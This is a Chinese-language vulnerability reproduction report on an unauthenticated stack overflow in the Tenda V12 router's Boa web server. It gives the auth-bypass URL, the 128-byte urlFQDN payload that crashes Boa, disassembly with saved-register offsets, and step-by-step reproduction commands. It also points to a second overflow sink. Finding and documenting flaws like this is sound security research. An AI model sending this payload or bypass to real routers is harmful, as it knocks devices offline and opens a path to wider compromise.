# VULN-v12-sweep2-formurl-urlfqdn —— Tenda V12 V56.1.1.11 `/boaform/formURL` `urlFQDN` 参数栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；MIPS32 大端 /
  uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求「深入挖掘超危与高危，直到找不到为止」（切片 2 内存破坏类穷尽扫，
  本报告是其第 2 个新 PASS）。非单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formURL`（boa `0x4c44c0`，
  URL `/boaform/formURL`）
- 触发：未授权 `POST /boaform/adminX/boaform/admin/formURL`（使用 `REPORT-VULN-v12-misc-authbypass.md`
  的 `auth_authorize` 前缀边界缺陷）带 `addFQDN=1` 与 `urlFQDN=<128 字节>`；
  普通路径 `/boaform/formURL` 未登录时被 Boa 302 到 `/admin/login.asp`（对照）
- 可观察现象（对照 → 触发）：
  - 对照 A：未授权 `POST /boaform/formURL`（同 payload）→ `302` `/admin/login.asp`，Boa 存活
  - 对照 B：绕过路径 + `urlFQDN=127 字节`（NUL 落在 saved `$fp` 前 1 字节）→ `HTTP 200`，Boa 存活
  - 触发：绕过路径 + `urlFQDN=128 字节` → **连接无响应被关闭**，随后 3 次
    `GET /admin/login.asp` 全部连接失败（Boa 进程已死）
- 证据（本目录）：
  - `evidence/VULN-v12-sweep2-formurl-urlfqdn.pcap` —— 103 帧真实抓包（31,532 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-sweep2-formurl-urlfqdn.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 静态反汇编、pcap 逐流摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- **不需要**管理员会话：`formURL` 自身没有认证检查。普通路径 `/boaform/formURL` 未登录被
  Boa 的 Auth 网关 302 到 `/admin/login.asp`（对照 A），但 `auth_authorize` 前缀边界缺陷
  （`REPORT-VULN-v12-misc-authbypass.md`）让
  `/boaform/adminX/boaform/admin/formURL` 以 `strstr(path, "/boaform/admin/")` 取到
  `formURL` 并在无会话状态下执行。
- 需要字段 `addFQDN` 非空（0x4c4898 `lb $t8,($t8); beqz -> 0x4c4b2c`）：进入 add 分支后继续走到
  `0x4c4a54` 对 `urlFQDN` 做 `strcpy`。`urlFQDN` 先被 `boaGetVar` 取到 `0x30($fp)`（0x4c4890）。
- 触发阈值（实测）：`urlFQDN` 128 字节。栈布局（静态）：
  - 帧：`addiu $sp,$sp,-0x160`，`sw $ra,0x15c($sp)`，`sw $fp,0x158($sp)`（0x4c44cc..0x4c44d4）
  - 拷贝目的：`fp+0xd8`（`addiu $t8,$fp,0xd8`，0x4c4a40）
  - saved `$fp` 距目的 0x158-0xd8 = **0x80 = 128** 字节；saved `$ra` 距目的 0x15c-0xd8 = 0x84 = 132 字节
  - 128 字节输入使 NUL 正落在 saved `$fp`（低字节被清零），函数返回时 `$fp` 被破坏 → Boa 崩溃
- 证据强度边界（如实）：
  - 本报告证明的是**内存破坏 → 进程崩溃（DoS）**；未构造可控 `$ra`/ROP，不声称 RCE 或控制流劫持。
    （saved `$ra` 在 132 字节处；本轮只做到「写坏 saved `$fp` 即崩溃」。）
  - 触发崩溃后，本实验镜像的 supervisor 不会自动拉起 Boa（见 §3 差异 3）；同一容器复跑前
    需要 `docker restart`。`repro-verify.sh` 重跑前已重启容器。
  - 同 handler 的第二个 sink `Keywd`（`strcpy(fp+0xc4)`，0x4c4f68）在同型代码路径里，未单独出 PoC；见 §7。
  - 未测真机固件（仅 qemu-mips-static + chroot 镜像）。

## 3. 复现环境

- 镜像 digest：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，`docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'`
  自发现）。
- 启动：`docker run -itdP --name v12b <image>`（`-P` 随机宿主端口，`docker port v12b 80/tcp`
  现查；无额外权限）。就绪约 1–2 秒（`HEALTHCHECK` 打 `/admin/login.asp`）。
  **注意**：`docker restart v12b` 之后 `-P` 的宿主端口会**变化**（本轮实测 56928 → 56935），
  每次重启后必须重新 `docker port v12b 80/tcp` 取端口。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁；MIB 播种默认凭据 `admin`/`admin`（本漏洞不依赖）。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活命令
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'` 会匹配到 `grep` 自身命令行，
     所以 supervisor 永远认为 Boa 还活着。复跑前必须 `docker restart`。
  4. 厂商 `boa` 未改动；本漏洞不依赖任何配置改动。

## 4. 复现步骤（可重跑）

```bash
# 0) 起环境
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12b "$IMG"
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200（约 1–2 秒）

# 1) 抓包（macOS 手工流程；状态在 ~/.cache/vuln-repro-capture/<ID>）
bash $KIT/scripts/capture-pcap.sh start VULN-v12-sweep2-formurl-urlfqdn --port $PORT --iface lo0 --max-secs 10
#    记下 STARTED 行的 nonce（本报告为 RV-00d57d42a466636bfb8de6c4）

# 2) 跑 PoC（REPRO_NONCE 带进每个请求的 X-Repro-Nonce 头）
REPRO_NONCE=<nonce> python3 poc/vuln-v12-sweep2-formurl-urlfqdn.py --target "http://127.0.0.1:$PORT"
#    → 6 项 check 全 PASS，末行 REPRO_VERDICT: PASS ...；Boa 被崩溃

# 3) 停包并归档
bash $KIT/scripts/capture-pcap.sh stop VULN-v12-sweep2-formurl-urlfqdn --summary
bash $KIT/scripts/capture-pcap.sh archive VULN-v12-sweep2-formurl-urlfqdn \
     evidence/VULN-v12-sweep2-formurl-urlfqdn.pcap        # 与其它写者串行化（withlock）
bash $KIT/scripts/capture-pcap.sh discard VULN-v12-sweep2-formurl-urlfqdn

# 4) 重启容器（崩溃的 Boa 不会自愈），取新端口
docker restart v12b
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200

# 5) 动态验证 + 写回 MANIFEST（withlock 包住）
python3 coordination/withlock.py bash $KIT/scripts/repro-verify.sh \
     poc/vuln-v12-sweep2-formurl-urlfqdn.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-sweep2-formurl-urlfqdn --nonce <nonce> \
     --report REPORT-VULN-v12-sweep2-formurl-urlfqdn.md --update-manifest
#    → REPRO_VERIFY: PASS（PoC 会再次崩溃 Boa；下一步候选前需再 docker restart）

# 6) 写报告后跑 delivery-check.sh
```

## 5. 判定依据（证据）

### 5.1 静态根因（厂商 `/bin/boa`，未改动；sha256 `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`）

`formURL`（`0x4c44c0`）：

```
0x4c4870  addiu $a1, $t8, -0x674c                    ; "addFQDN"
0x4c487c  jalr  boaGetVar(req, "addFQDN", "")
0x4c4890  sw    $v0, 0x30($fp)                       ; 存 addFQDN
0x4c4894  lw    $t8, 0x30($fp)
0x4c4898  lb    $t8, ($t8)
0x4c489c  beqz  $t8, 0x4c4b2c                        ; addFQDN 为空则跳过 add 分支
  ...
0x4c4a40  addiu $t8, $fp, 0xd8                       ; dst = fp+0xd8（urlFQDN 槽）
0x4c4a44  move  $a0, $t8
0x4c4a48  lw    $a1, 0x30($fp)                       ; src = urlFQDN 值
0x4c4a54  jalr  strcpy                               ; strcpy(fp+0xd8, urlFQDN)，无界
```

栈帧（`0x4c44cc..0x4c44d4`）：`addiu $sp,$sp,-0x160`；`sw $ra,0x15c($sp)`；`sw $fp,0x158($sp)`。
`saved $fp` 距拷贝目的 0x158-0xd8 = 0x80 = 128 字节。

同 handler 还有第二个同型无界拷贝：`Keywd` → `strcpy(fp+0xc4)`（0x4c4f54..0x4c4f68），
`saved $fp` 距该目的 0x158-0xc4 = 0x94 = 148 字节。本报告只验证了先执行的 `urlFQDN`（见 §7）。

### 5.2 PCAP

- 文件：`evidence/VULN-v12-sweep2-formurl-urlfqdn.pcap`
- 帧数：103，字节数：31,532
- sha256：`921a2e0cbfcd70e663cefcac23c0996e5efadcba8fbfee9b2ce80d0a71b94329`
- 本次运行 nonce：`RV-00d57d42a466636bfb8de6c4`（MANIFEST `nonce` 字段；pcap 原始字节中出现 10 次
  —— 来自每个请求的 `X-Repro-Nonce` 头，证明抓包来自本次 PoC 运行）
- 会话摘要：10 条 TCP 会话；最后 3 条只有 SYN/SYN-ACK/ACK（对端无 HTTP 响应，Boa 已死）
- HTTP 请求/响应序列（`tshark -Y http.request/http.response`）：

| 帧 | 请求 | 响应码 | 说明 |
|---|---|---|---|
| 5 | GET `/admin/login.asp` | 200（frame 9） | 基线：Boa 在线 |
| 17 | GET `/easySet.html` | 302（frame 21） | setup：未授权 |
| 29 | POST `/boaform/formURL`（urlFQDN 128 B） | 302（frame 33） | **对照 A**：普通路径被拦，handler 不执行 |
| 41 | GET `/admin/login.asp` | 200（frame 45） | 对照 A 后 Boa 存活 |
| 53 | POST `/boaform/adminX/boaform/admin/formURL`（urlFQDN 127 B） | 200（frame 57） | **对照 B**：边界长度，handler 执行 |
| 65 | GET `/admin/login.asp` | 200（frame 69） | 对照 B 后 Boa 存活 |
| 77 | POST `/boaform/adminX/boaform/admin/formURL`（urlFQDN 128 B） | **无响应** | **触发**：连接被关闭 |
| 87 / 94 / 101 | GET `/admin/login.asp` | 连接失败 | Boa 已死 |

请求体实测（pcap 原文）：frame 29 = `addFQDN=1&urlFQDN=<128×A>`（Content-Length 146）；
frame 53 = `addFQDN=1&urlFQDN=<127×A>`（Content-Length 145）；
frame 77 = 同 frame 29（Content-Length 146），响应为空。

### 5.3 关键响应

- 触发（frame 77）：TCP 连接被对端关闭，无任何 HTTP 响应字节（`raw=0`）。
- 触发后：3 次 `GET /admin/login.asp` 均 `connect-failed`（`ConnectionRefusedError`），
  Boa 进程已死。
- 对照 B（frame 53）：`HTTP/1.0 200 OK`、body 为空（handler 正常返回），随后 `GET /admin/login.asp` 200。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | GET `/admin/login.asp` | 200 | 200 |
| setup | GET `/easySet.html` | 302 login | 302 `/admin/login.asp` |
| 对照 A | 未授权 POST `/boaform/formURL`，urlFQDN 128B | 302 login，handler 不执行，Boa 存活 | 302 `/admin/login.asp`，随后 200 存活 |
| 对照 B | 绕过路径 POST，urlFQDN 127B | 200，Boa 存活 | 200（空 body），随后 200 存活 |
| **触发** | 绕过路径 POST，urlFQDN 128B | 连接关闭，Boa 死亡 | 无响应，3 次探测 connect-failed |
| 复现 | `repro-verify.sh` 重跑 | REPRO_VERIFY: PASS | （见 MANIFEST `verdict`/`verified_at`） |

判定标准：对照（普通路径）被拦且 handler 不执行；边界对照（127B）不崩溃；触发（128B）因
NUL 落在 saved `$fp` 导致 Boa 退出 → PASS。`repro-verify.sh` 复核结论：`REPRO_VERIFY: PASS`
（6/6 checks，退出码 0）。

## 7. 没测 / 未成功的部分（如实边界）

- 只证明到**崩溃（DoS）**：未构造可控 `$ra`（距目的 132 字节）、未做 ROP/可控跳转，不声称 RCE。
- 同 handler 的 `Keywd`（`strcpy(fp+0xc4)`，saved `$fp` 偏移 148）也是同型无界拷贝，
  但 `urlFQDN` 路径先执行，本 PoC 只触发 `urlFQDN`；未单独出 PoC。
- 未验证真实硬件固件（仅实验镜像 qemu-mips-static + chroot）。
- 崩溃后容器需 `docker restart`（见 §3 差异 3）；重跑前须重新取端口。
- 未逐一枚举绕过路径的其它同义写法（只用了 `adminX` 这一种，已在 authbypass 报告中记录）。

## 8. 参考

- 同目录 `REPORT-VULN-v12-misc-authbypass.md`（未授权可达前置：`auth_authorize` `0x42122c`，
  `handleForm` `strstr(path, "/boaform/admin/")` `0x42343c`）
- 同目录 `REPORT-VULN-v12-sweep2-formpptp-server.md`（同型 strcpy 溢出，本线第 1 个 PASS）
- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；`boa` sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`
